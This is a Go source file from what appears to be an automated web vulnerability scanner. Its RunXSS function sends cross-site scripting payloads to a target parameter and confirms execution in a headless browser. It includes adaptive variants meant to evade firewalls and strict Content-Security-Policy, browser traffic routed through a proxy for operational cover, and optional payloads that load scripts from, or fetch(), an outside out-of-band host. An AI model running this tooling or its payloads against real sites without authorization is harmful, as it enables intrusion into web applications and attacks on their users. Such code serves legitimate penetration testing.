package validators

import (
	"context"
	"net/http"
	"strings"

	"github.com/Autumn-27/artex/payload"
)

// RunXSS 验证 XSS 类（v1=反射+上下文机械断言，执行确认留给浏览器步骤）：
//  1. 反射探针——注入带唯一标记的 SVG/onload payload，断言响应含「未转义」的
//     payload 关键片段（<svg 原样出现、&lt;svg 不算）且与标记同现（排除静态误配）；
//  2. CSP 核查——严格 CSP（script-src/default-src 且无 unsafe-inline）时
//     verdict 降为 warn：反射确认但执行大概率被拦。
//
// verdict：原始反射+宽松 CSP → pass；原始反射+严格 CSP → warn；
// 仅转义反射（&lt;svg）→ fail（带「已转义」结论）；无反射 → fail。
// XSSOptions 是 XSS 验证的可选项：Browser=true 时反射命中后自动跑无头浏览器
// 执行断言（本机无浏览器自动跳过）；ProxyURL 让浏览器探针走平台出口（OPSEC）。
type XSSOptions struct {
	Browser        bool
	ProxyURL       string
	StoreVerifyURL string
	OOBURL         string
	Spec           *TargetSpec
}

func RunXSS(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...XSSOptions) *Result {
	var xo XSSOptions
	for _, o := range opts {
		xo = o
	}
	var spec TargetSpec
	if xo.Spec != nil {
		spec = *xo.Spec
	}
	if pIn := strings.ToLower(strings.TrimSpace(spec.ParamIn)); strings.TrimSpace(spec.Method) == "" && (pIn == "json" || pIn == "form" || pIn == "body") {
		spec.Method = http.MethodPost
	}
	marker := "px" + token // 探针标记（payload 内嵌 token，排除响应里恰好同串的误配）
	canaryVal := marker + `q"'<>`
	// Stage 1: Observe reflection context, surviving characters & CSP before synthesizing tailored probes.
	ctxProbe := "html_text"
	surviving := ""
	obsCSP := ""
	if _, cBody, cHdr, _, cerr := doSpecProbe(ctx, client, targetURL, param, canaryVal, spec); cerr == nil && strings.Contains(cBody, marker) {
		ctxProbe, surviving = payload.DetectXSSContext(cBody, marker)
		obsCSP = cHdr.Get("Content-Security-Policy")
		spec.DetectedContext = ctxProbe
		spec.SurvivingChars = surviving
		spec.ObservedCSP = obsCSP
	}

	defaults := []string{
		"\"><svg/onload=alert(1)>" + marker + "<",
		"'-alert(1)-'" + marker,
		"<img src=x onerror=alert(1)>" + marker,
		"\" onfocus=alert(1) autofocus=\" " + marker,
		"<details/open/ontoggle=alert(1)>" + marker,
		"javascript:alert(1)//" + marker,
	}
	if strings.TrimSpace(xo.OOBURL) != "" {
		oob := strings.TrimSpace(xo.OOBURL)
		defaults = append(defaults,
			`"><script src="`+oob+`?m=`+marker+`"></script>`,
			`"><img src=x onerror="fetch('`+oob+`?m=`+marker+`')">`,
		)
	}
	if ctxProbe != "none" {
		cands := payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
			VulnClass:      "xss",
			Context:        ctxProbe,
			CSPHeader:      obsCSP,
			Nonce:          marker,
			SurvivingChars: surviving,
		})
		synthesized := make([]string, 0, len(cands)+len(defaults))
		seen := map[string]bool{}
		for _, c := range cands {
			if !seen[c.Payload] {
				seen[c.Payload] = true
				synthesized = append(synthesized, c.Payload)
			}
		}
		for _, d := range defaults {
			if !seen[d] {
				seen[d] = true
				synthesized = append(synthesized, d)
			}
		}
		defaults = synthesized
	}
	payloads := customPayloadsOf(spec, defaults)
	rawTagSignatures := []string{
		"<svg/onload=",
		"<img src=x onerror=",
		"<img/src=1/onerror=",
		"<details/open/ontoggle=",
		"<iframe srcdoc=",
		"<script>alert(",
	}
	var probes []ProbeResult
	rawReflection := false
	escapedReflection := false
	strict := false
	wafBlocked := false
	rateLimited := false
	matchedPayload := payloads[0]

	evalPayloads := payloads
	wafWavesDone := 0
	maxWAFWaves := resolveSpecWaveCount(spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves, 1)
	cspWavesDone := 0
	maxCSPWaves := resolveSpecWaveCount(spec.AdaptiveCSPWaves, spec.UnlimitedCSPWaves, 1)
	maxDOMCands := resolveSpecWaveCount(spec.DOMCandidates, spec.UnlimitedDOMCands, 1)
	seenEval := make(map[string]bool, len(evalPayloads)+16)
	for _, ep := range evalPayloads {
		seenEval[ep] = true
	}
	var rawCandidates []string
	addRawCandidate := func(p string) {
		for _, ex := range rawCandidates {
			if ex == p {
				return
			}
		}
		if len(rawCandidates) < maxDOMCands {
			rawCandidates = append(rawCandidates, p)
		}
	}
	for idx := 0; idx < len(evalPayloads); idx++ {
		v := evalPayloads[idx]
		status, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
		name := "reflection_raw"
		if err != nil {
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "请求失败: " + err.Error()})
			continue
		}
		if status == http.StatusTooManyRequests {
			rateLimited = true
		}
		if isWAFBlockStatus(status) {
			wafBlocked = true
			if wafWavesDone < maxWAFWaves && len(spec.CustomPayloads) == 0 {
				added := adaptiveWAFPayloadsWave("xss", spec, marker, "", wafWavesDone, seenEval)
				if len(added) == 0 {
					wafWavesDone = maxWAFWaves
				} else {
					evalPayloads = append(evalPayloads, added...)
					wafWavesDone++
				}
			}
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "触发 WAF/限流拦截 (" + itoa(status) + ")，切入自适应 WAF 绕过变异"})
			continue
		}
		if strings.Contains(body, marker) {
			ct := strings.ToLower(hdr.Get("Content-Type"))
			nosniff := strings.Contains(strings.ToLower(hdr.Get("X-Content-Type-Options")), "nosniff")
			isXMLOnly := strings.Contains(ct, "application/xml") && !strings.Contains(ct, "xhtml")
			nonMarkupCT := strings.Contains(ct, "application/json") || strings.Contains(ct, "application/octet-stream") || strings.Contains(ct, "text/csv") || (strings.Contains(ct, "text/plain") && nosniff) || isXMLOnly
			isRaw := false
			if !nonMarkupCT {
				for _, sig := range rawTagSignatures {
					off := 0
					for {
						idx := strings.Index(body[off:], sig)
						if idx < 0 {
							break
						}
						absIdx := off + idx
						if !inInertHTMLContext(body, absIdx) {
							isRaw = true
							break
						}
						off = absIdx + len(sig)
					}
					if isRaw {
						break
					}
				}
				// Context-aware checks for non-tag breakouts (script block, template literal, attribute breakout, href=javascript:)
				if !isRaw && (strings.Contains(v, "alert('"+marker) || strings.Contains(v, `alert("`+marker) || strings.Contains(v, "'-alert(1)-'")) {
					if reflectedInScriptContext(body, v) || reflectedInScriptContext(body, "'-alert(1)-'") {
						isRaw = true
					}
				}
				if !isRaw && (strings.Contains(v, "onfocus=alert") || strings.Contains(v, "onmouseover=alert") || strings.Contains(v, "onanimationstart=alert")) {
					if reflectedInTagAttrContext(body, v) || reflectedInTagAttrContext(body, "\" onfocus=alert(1) autofocus=\"") {
						isRaw = true
					}
				}
				if !isRaw && (strings.Contains(v, "javascript:alert(") || strings.Contains(v, "java%09script:alert(")) {
					if reflectedInURISink(body, v) || reflectedInURISink(body, "javascript:alert(1)//") {
						isRaw = true
					}
				}
				// Also allow custom payload exact unescaped match when marker present outside inert tags/comments
				if !isRaw && strings.Contains(v, "<") {
					if idx := strings.Index(body, v); idx >= 0 && !inInertHTMLContext(body, idx) {
						isRaw = true
					}
				}
			}
			if isRaw {
				rawReflection = true
				matchedPayload = v
				addRawCandidate(v)
				csp := hdr.Get("Content-Security-Policy")
				strict = strictCSP(csp)
				probes = append(probes, ProbeResult{
					Name: name, Injected: v, Hit: !strict,
					Detail: verdictText(!strict,
						"payload 未转义原样反射（含 "+marker+" 标记）；CSP "+cspNote(strict, csp),
						"payload 未转义原样反射（含 "+marker+" 标记），检测到严格 CSP（"+csp+"）——继续尝试 CSP 绕过 Gadget 与浏览器执行验证",
					),
				})
				if !strict {
					if !xo.Browser || len(rawCandidates) >= maxDOMCands {
						break
					}
					continue
				}
				if cspWavesDone < maxCSPWaves && len(spec.CustomPayloads) == 0 {
					for _, cand := range payload.SynthesizeAdaptivePayloads(payload.AdaptiveSpec{
						VulnClass: "xss",
						CSPHeader: csp,
						WAFVendor: wafVendorOrGeneric(spec.WAFVendor),
						Nonce:     marker,
					}) {
						if strings.Contains(cand.Technique, "csp_") || strings.Contains(cand.Technique, "dom_clobber") || strings.Contains(cand.Technique, "iframe_srcdoc") {
							p := cand.Payload
							if cspWavesDone > 0 {
								if enc := ([]string{"", "double_url", "unicode_fullwidth", "html_entity_dec", "chunked_comment"})[cspWavesDone%5]; enc != "" {
									if tp := payload.TransformWebPayload(p, enc); tp != "" {
										p = tp
									}
								}
							}
							if p != "" && !seenEval[p] {
								seenEval[p] = true
								evalPayloads = append(evalPayloads, p)
							}
						}
					}
					cspWavesDone++
				}
				continue
			}
			escapedReflection = true
			probes = append(probes, ProbeResult{
				Name: name, Injected: v, Hit: false,
				Detail: "标记有反射但 payload 已被 HTML/JS 转义——不可执行",
			})
		} else {
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "标记无反射"})
		}
	}

	switch {
	case rawReflection:
		if xo.Browser {
			candsToRun := rawCandidates
			if len(candsToRun) == 0 {
				candsToRun = []string{matchedPayload}
			}
			var lastBres BrowserExecResult
			paramIn := strings.ToLower(strings.TrimSpace(spec.ParamIn))
			for _, candPayload := range candsToRun {
				execURL := targetURL
				if paramIn == "" || paramIn == "query" {
					if u, err := injectSpec(targetURL, param, candPayload, spec.RawQueryPreserve); err == nil {
						execURL = u
					}
				}
				bres := ProbeBrowserSpec(ctx, BrowserExecRequest{
					ProbeURL: execURL,
					ProxyURL: xo.ProxyURL,
					Method:   spec.Method,
					ParamIn:  paramIn,
					Param:    param,
					Payload:  candPayload,
					Canary:   marker,
					BaseBody: spec.BaseBody,
					Headers:  spec.Headers,
				})
				lastBres = bres
				probes = append(probes, ProbeResult{
					Name: "browser_exec", Injected: candPayload, Hit: bres.Executed, Detail: bres.Detail,
				})
				if bres.Executed {
					note := "浏览器执行断言通过：alert() 真实触发，XSS 执行级证据完整。"
					if strict {
						note = "浏览器执行断言通过（CSP 绕过执行确认）：strict CSP 下 alert()/DOM sink 仍真实触发。"
					}
					r := finalizeResultFlags(joinProbes("xss", token, probes, note), wafBlocked, rateLimited)
					if surviving != "" {
						r.SurvivingTokens = []string{surviving}
					}
					return r
				}
				if bres.Skipped {
					break
				}
			}
			if lastBres.Skipped {
				r := joinProbes("xss", token, probes, "")
				r.Verdict = VerdictWarn
				r.Marker = ""
				r.Note = "反射确认但执行断言跳过（" + lastBres.Detail + "）。"
				r.BlockingLayer = "browser_skipped"
				if surviving != "" {
					r.SurvivingTokens = []string{surviving}
				}
				return finalizeResultFlags(r, wafBlocked, rateLimited)
			}
			if strict {
				r := joinProbes("xss", token, probes, "")
				r.Verdict = VerdictWarn
				r.Marker = ""
				r.Note = "反射确认但严格 CSP 阻止浏览器执行，降级为 warn。"
				r.BlockingLayer = "strict_csp"
				if surviving != "" {
					r.SurvivingTokens = []string{surviving}
				}
				return finalizeResultFlags(r, wafBlocked, rateLimited)
			}
			r := joinProbes("xss", token, probes, "")
			r.Verdict = VerdictFail
			r.Marker = ""
			r.Note = "反射确认但浏览器实测未触发弹窗——payload 在真实 DOM 中不执行，降级为疑似。"
			r.BlockingLayer = "browser_no_exec"
			if surviving != "" {
				r.SurvivingTokens = []string{surviving}
			}
			return finalizeResultFlags(r, wafBlocked, rateLimited)
		}
		if strict {
			r := joinProbes("xss", token, probes, "")
			r.Verdict = VerdictWarn
			r.Marker = "" // warn 不发 pass 标记
			r.Note = "反射确认但 CSP 严格：执行存疑，用浏览器 MCP 实测或开 Browser 选项验证绕过。"
			return finalizeResultFlags(r, wafBlocked, rateLimited)
		}
		return finalizeResultFlags(joinProbes("xss", token, probes, "反射+上下文机验通过；执行级确认建议用浏览器 MCP 运行该 payload 或开 Browser 选项。"), wafBlocked, rateLimited)
	case escapedReflection && strings.TrimSpace(xo.StoreVerifyURL) == "":
		r := joinProbes("xss", token, probes, "")
		r.Note = "参数有回显但已转义——本组探针无法确认 XSS。"
		r.BlockingLayer = "escaped"
		if surviving != "" {
			r.SurvivingTokens = []string{surviving}
		}
		return finalizeResultFlags(r, wafBlocked, rateLimited)
	}
	if !rawReflection && strings.TrimSpace(xo.StoreVerifyURL) != "" {
		storeSpec := deriveSpec(spec, func(s *TargetSpec) {
			s.Method = http.MethodGet
			s.ParamIn = ""
		})
		st, sBody, sHdr, _, sErr := doSpecProbe(ctx, client, strings.TrimSpace(xo.StoreVerifyURL), "", "", storeSpec)
		if sErr == nil && st > 0 && strings.Contains(sBody, marker) {
			ct := strings.ToLower(sHdr.Get("Content-Type"))
			if !strings.Contains(ct, "application/json") && !strings.Contains(ct, "text/plain") {
				for _, sig := range rawTagSignatures {
					matchedStored := false
					off := 0
					for {
						idx := strings.Index(sBody[off:], sig)
						if idx < 0 {
							break
						}
						absIdx := off + idx
						if !inInertHTMLContext(sBody, absIdx) {
							matchedStored = true
							break
						}
						off = absIdx + len(sig)
					}
					if matchedStored {
						rawReflection = true
						strict = strictCSP(sHdr.Get("Content-Security-Policy"))
						landingIdx := len(probes)
						probes = append(probes, ProbeResult{
							Name: "stored_xss_landing", Injected: marker, Hit: !strict,
							Detail: verdictText(!strict, "Stored XSS verified on landing URL ("+marker+")", "Stored XSS reflected on landing URL under strict CSP"),
						})
						if xo.Browser {
							bres := ProbeBrowserSpec(ctx, BrowserExecRequest{
								ProbeURL: strings.TrimSpace(xo.StoreVerifyURL),
								ProxyURL: xo.ProxyURL,
								Method:   http.MethodGet,
								Canary:   marker,
								Headers:  spec.Headers,
							})
							probes = append(probes, ProbeResult{Name: "stored_browser_exec", Injected: marker, Hit: bres.Executed, Detail: bres.Detail})
							if bres.Executed {
								return finalizeResultFlags(joinProbes("xss", token, probes, "Stored XSS browser execution confirmed"), wafBlocked, rateLimited)
							}
							if !bres.Skipped {
								probes[landingIdx].Hit = false
								r := joinProbes("xss", token, probes, "Stored XSS reflected on landing URL but browser execution failed")
								r.Verdict = VerdictWarn
								r.Marker = ""
								return finalizeResultFlags(r, wafBlocked, rateLimited)
							}
						}
						if !strict {
							return finalizeResultFlags(joinProbes("xss", token, probes, "Stored XSS landing verification confirmed"), wafBlocked, rateLimited)
						}
						break
					}
				}
			}
		}
	}
	r := joinProbes("xss", token, probes, "")
	if wafBlocked {
		r.BlockingLayer = "waf_block"
	}
	if surviving != "" {
		r.SurvivingTokens = []string{surviving}
	}
	return finalizeResultFlags(r, wafBlocked, rateLimited)
}

func cspNote(strict bool, csp string) string {
	if strict {
		return "严格"
	}
	if csp == "" {
		return "缺失（无 CSP 限制）"
	}
	return "宽松"
}

func reflectedInScriptContext(body, sig string) bool {
	idx := strings.Index(body, sig)
	if idx < 0 {
		return false
	}
	prefix := strings.ToLower(body[:idx])
	open := strings.LastIndex(prefix, "<script")
	closeTag := strings.LastIndex(prefix, "</script")
	return open >= 0 && open > closeTag
}

func reflectedInTagAttrContext(body, sig string) bool {
	idx := strings.Index(body, sig)
	if idx < 0 {
		return false
	}
	prefix := body[:idx]
	open := strings.LastIndexByte(prefix, '<')
	closeBracket := strings.LastIndexByte(prefix, '>')
	return open >= 0 && open > closeBracket
}

func reflectedInURISink(body, sig string) bool {
	idx := strings.Index(body, sig)
	if idx < 0 {
		return false
	}
	start := idx - 24
	if start < 0 {
		start = 0
	}
	win := strings.ToLower(body[start:idx])
	for _, attr := range []string{"href=", "src=", "action=", "formaction=", "data="} {
		if strings.Contains(win, attr) {
			return true
		}
	}
	return false
}

func inInertHTMLContext(body string, idx int) bool {
	if idx <= 0 || idx > len(body) {
		return false
	}
	prefix := strings.ToLower(body[:idx])
	if openC := strings.LastIndex(prefix, "<!--"); openC >= 0 {
		closeC := strings.LastIndex(prefix, "-->")
		if openC > closeC {
			return true
		}
	}
	for _, tag := range []string{"textarea", "title", "noscript"} {
		if openT := strings.LastIndex(prefix, "<"+tag); openT >= 0 {
			closeT := strings.LastIndex(prefix, "</"+tag)
			if openT > closeT {
				return true
			}
		}
	}
	return false
}
